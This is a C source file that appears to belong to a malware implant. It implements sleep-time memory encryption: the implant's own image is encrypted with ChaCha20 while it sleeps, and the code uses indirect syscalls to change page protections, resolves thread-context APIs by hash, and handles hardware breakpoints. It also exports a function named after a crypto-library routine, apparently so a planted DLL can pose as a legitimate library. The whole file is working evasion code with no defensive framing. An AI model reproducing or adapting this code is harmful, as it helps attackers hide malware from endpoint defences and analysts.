
#include "vba.h"

#include "../chacha20.h"
#include "preflight.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0)
#endif

#ifdef dbg_on
#define dbg(m) ss_dbg(m)
#else
#define dbg(m) ((void)0)
#endif

#ifdef vba

extern const unsigned int g_h_getthreadcontext;
extern const unsigned int g_h_setthreadcontext;

static ctx_t* g_vba_ctx;
static unsigned char* g_vba_base;
static size_t g_vba_len;
static unsigned char g_vba_key[32];
static unsigned char g_vba_nonce[12];
static unsigned int g_vba_epoch;
static int g_vba_ready;
static int g_vba_busy;

typedef BOOL(WINAPI* vba_threadctx_t)(HANDLE, LPCONTEXT);
static vba_threadctx_t g_vba_gettc;
static vba_threadctx_t g_vba_settc;

static void vba_stretch(unsigned long long* seed, unsigned char* out, int n) {
    int i;
    for (i = 0; i < n; i++) {
        unsigned long long z = (*seed += 0x9E3779B97F4A7C15ULL);
        z = (z ^ (z >> 30)) * 0xBF58476D1CE4E5B9ULL;
        z = (z ^ (z >> 27)) * 0x94D049BB133111EBULL;
        z ^= z >> 31;
        out[i] = (unsigned char)(z >> ((i & 7) * 8));
    }
}

static int vba_ctx_fns(ctx_t* ctx) {
    PVOID base;
    if (g_vba_gettc && g_vba_settc)
        return 1;
    base = ctx->kernelbase ? ctx->kernelbase : ctx->kernel32;
    if (!base)
        return 0;
    if (!g_vba_gettc)
        g_vba_gettc = (vba_threadctx_t)ss_export_by_hash(ctx, base, g_h_getthreadcontext);
    if (!g_vba_settc)
        g_vba_settc = (vba_threadctx_t)ss_export_by_hash(ctx, base, g_h_setthreadcontext);
    return (g_vba_gettc && g_vba_settc) ? 1 : 0;
}

static void vba_plain_sleep(ctx_t* ctx, unsigned int ms) {
    LARGE_INTEGER t;
    if (!ctx || !ctx->NtDelayExecution || !ms)
        return;
    t.QuadPart = -(LONGLONG)ms * 10000;
    ctx->NtDelayExecution(FALSE, &t);
}

static int vba_protect(void* addr, size_t len, unsigned long newprot) {
    void* base = addr;
    unsigned long long sz = (unsigned long long)len;
    unsigned long old = 0;
    if (!ssn_NtProtectVirtualMemory)
        return 0;
    return NT_SUCCESS(sl_NtProtectVirtualMemory((HANDLE)-1, &base, &sz, newprot, &old)) ? 1 : 0;
}

#endif

void ss_vba_init(ctx_t* ctx, void* base, unsigned long long len) {
    (void)ctx; (void)base; (void)len;
#ifdef vba
    unsigned long long seed;
    if (!ctx || !base || !len)
        return;

    g_vba_ready = 0;
    g_vba_ctx = ctx;
    g_vba_base = (unsigned char*)base;
    g_vba_len = (size_t)len;
    seed = __builtin_ia32_rdtsc()
         ^ ((unsigned long long)(uintptr_t)base * 0x9E3779B97F4A7C15ULL)
         ^ ((unsigned long long)len << 32)
         ^ 0xD1B54A32D192ED03ULL;
    vba_stretch(&seed, g_vba_key, (int)sizeof(g_vba_key));
    vba_stretch(&seed, g_vba_nonce, (int)sizeof(g_vba_nonce));
    g_vba_epoch = 0;
    vba_ctx_fns(ctx);
    g_vba_ready = 1;
    dbg("vba_init");
#endif
}

void ss_vba_detach(void) {
#ifdef vba
    if (g_vba_ready) {
        g_vba_ready = 0;
        g_vba_busy = 0;
        g_vba_base = 0;
        g_vba_len = 0;
        dbg("vba_detach");
    }
#endif
}

void ss_vba_sleep(ctx_t* ctx, unsigned int ms) {
    (void)ctx; (void)ms;
#ifdef vba
    unsigned char nonce[12];
    CONTEXT saved;
    unsigned int e;
    int hwbp = 0;
    int dec = 1;

    if (!g_vba_ready || !ms) {

        vba_plain_sleep(ctx ? ctx : g_vba_ctx, ms);
        return;
    }
    if (!ctx)
        ctx = g_vba_ctx;
    if (g_apt_disable_optional) {

        vba_plain_sleep(ctx, ms);
        return;
    }
    if (g_vba_busy) {

        dbg("vba_plain_busy");
        vba_plain_sleep(ctx, ms);
        return;
    }
    g_vba_busy = 1;
    if (!vba_protect(g_vba_base, g_vba_len, PAGE_READWRITE)) {
        dbg("vba_encprot_fail");
        g_vba_busy = 0;
        vba_plain_sleep(ctx, ms);
        return;
    }

    {
        unsigned char* raw = (unsigned char*)&saved;
        size_t i;
        for (i = 0; i < sizeof(saved); i++)
            raw[i] = 0;
        saved.ContextFlags = 0x00100000;
        if (vba_ctx_fns(ctx) &&
            g_vba_gettc((HANDLE)(LONG_PTR)-2 , &saved)) {
            hwbp = (saved.Dr0 || saved.Dr1 || saved.Dr2 || saved.Dr3 ||
                    saved.Dr7) ? 1 : 0;
        } else {
            dbg("vba_hwbp_skip");
        }
    }

    e = g_vba_epoch;
    nonce[0] = g_vba_nonce[0]; nonce[1] = g_vba_nonce[1]; nonce[2] = g_vba_nonce[2];
    nonce[3] = g_vba_nonce[3]; nonce[4] = g_vba_nonce[4]; nonce[5] = g_vba_nonce[5];
    nonce[6] = g_vba_nonce[6]; nonce[7] = g_vba_nonce[7]; nonce[8] = g_vba_nonce[8];
    nonce[9] = g_vba_nonce[9]; nonce[10] = g_vba_nonce[10]; nonce[11] = g_vba_nonce[11];
    nonce[0] ^= (unsigned char)(e);
    nonce[1] ^= (unsigned char)(e >> 8);
    nonce[2] ^= (unsigned char)(e >> 16);
    nonce[3] ^= (unsigned char)(e >> 24);
    chacha20_xor(g_vba_key, nonce, g_vba_base, g_vba_len);
    g_vba_epoch = e + 1;
    dbg("vba_enc");
    dbg("vba_sleep");
    vba_plain_sleep(ctx, ms);

    if (!vba_protect(g_vba_base, g_vba_len, PAGE_READWRITE) &&
        !vba_protect(g_vba_base, g_vba_len, PAGE_READWRITE)) {
        dbg("vba_decprot_fail");
        dec = 0;
    }
    if (dec) {
        chacha20_xor(g_vba_key, nonce, g_vba_base, g_vba_len);
        if (!vba_protect(g_vba_base, g_vba_len, PAGE_EXECUTE_READ))
            dbg("vba_execprot_fail");
        dbg("vba_dec");
    }
    if (hwbp && !g_vba_settc((HANDLE)(LONG_PTR)-2, &saved))
        dbg("vba_hwbp_repf");
    g_vba_busy = 0;
#endif
}

#ifdef vba

__declspec(dllexport) void WINAPI nettle_ctr_crypt64(unsigned int ms) {
    dbg("vba_hook");
    ss_vba_sleep(g_vba_ctx, ms);
}
#endif
